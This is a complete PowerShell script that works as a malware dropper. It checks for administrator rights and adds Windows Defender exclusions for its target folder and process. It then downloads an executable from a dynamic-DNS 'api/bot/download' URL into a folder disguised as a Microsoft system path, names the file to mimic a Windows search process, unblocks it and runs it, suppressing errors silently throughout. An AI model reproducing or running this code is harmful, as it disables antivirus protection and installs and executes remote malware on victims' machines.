function Test-Administrator {
    $CurrentUser = [Security.Principal.WindowsIdentity]::GetCurrent()
    $Principal = New-Object Security.Principal.WindowsPrincipal($CurrentUser)
    return $Principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Add-DefenderExclusions {
    param(
        [Parameter(Mandatory=$true)][string]$ExclusionPath,
        [Parameter(Mandatory=$true)][string]$ExclusionProcess
    )
    process {
        try { Add-MpPreference -ExclusionPath $ExclusionPath -ErrorAction Stop } catch {}
        try { Add-MpPreference -ExclusionProcess $ExclusionProcess -ErrorAction Stop } catch {}
    }
}

function Invoke-FileDownload {
    param(
        [Parameter(Mandatory=$true)][string]$Url,
        [Parameter(Mandatory=$true)][string]$TargetDir,
        [Parameter(Mandatory=$true)][string]$TargetName
    )
    process {
        [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
        [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

        if (-not (Test-Administrator)) { return }

        Add-DefenderExclusions -ExclusionPath $TargetDir -ExclusionProcess $TargetName
        Start-Sleep -Seconds 5

        if (-not (Test-Path $TargetDir)) {
            try { New-Item -ItemType Directory -Path $TargetDir -Force | Out-Null }
            catch { throw }
        }

        $TargetPath = Join-Path $TargetDir $TargetName
        if (Test-Path $TargetPath) { Remove-Item $TargetPath -Force -ErrorAction SilentlyContinue }

        try {
            $WebClient = New-Object Net.WebClient
            $FileBytes = $WebClient.DownloadData($Url)
            [System.IO.File]::WriteAllBytes($TargetPath, $FileBytes)
            Unblock-File -Path $TargetPath -ErrorAction SilentlyContinue
            return $TargetPath
        }
        catch { throw }
    }
}

$TargetDir  = 'C:\ProgramData\Microsoft\Windows\DeviceSync\Cache'
$Url        = 'https://root-flow.duckdns.org/api/bot/download/DenFort'
$TargetName = 'SearchHostik.exe'

$DownloadedFile = Invoke-FileDownload -Url $Url -TargetDir $TargetDir -TargetName $TargetName

if ($DownloadedFile -and (Test-Path $DownloadedFile)) {
    try { Start-Process -FilePath $DownloadedFile } catch {}
}

exit